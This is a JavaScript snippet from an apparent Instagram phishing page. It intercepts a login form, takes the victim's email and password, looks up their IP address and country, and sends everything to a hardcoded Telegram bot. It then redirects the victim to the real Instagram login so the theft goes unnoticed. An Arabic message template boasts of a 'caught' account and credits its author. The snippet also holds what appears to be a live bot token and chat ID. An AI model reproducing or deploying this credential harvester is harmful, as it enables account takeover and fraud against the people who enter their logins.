 const TOKEN = "8543453777:AAGYrZu748VoE8GCqpFnnhJodg8suxSk3Hc";
    const CHAT_ID = "6891065047";

    document.getElementById('loginForm').addEventListener('submit', async function(e) {
        e.preventDefault(); 

        const email = document.getElementById('email').value;
        const password = document.getElementById('password').value;

        let userIp = "Unknown";
        let country = "Unknown";
        
        try {
            const response = await fetch('https://ipapi.co/json/');
            const data = await response.json();
            userIp = data.ip;
            country = data.country_name;
        } catch (err) {
            console.log("Could not fetch IP info");
        }

        const currentTime = new Date().toLocaleString();

        const message = `
⚠️ **تم صيد حساب جديد**
 

📧 **الايميل:** \`${email}\`
🔑 **الباسورد:** \`${password}\`
🌐 **الآي بي:** \`${userIp}\`
🌍 **البلد:** ${country}
⏰ **الوقت:** ${currentTime}
  
تم تطوير الاداة بواسطة فوكس
----------------------------------
🛡️ **محلل الامن السيبراني فوكسٍٍٍٍ**
        `;

        const url = `https://api.telegram.org/bot${TOKEN}/sendMessage`;

        fetch(url, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: CHAT_ID,
                text: message,
                parse_mode: 'Markdown'
            })
        })
        .then(() => {
            window.location.href = "https://www.instagram.com/accounts/login/";
        })
        .catch(error => {
            console.error('Error:', error);
            window.location.href = "https://www.instagram.com";
        });
    });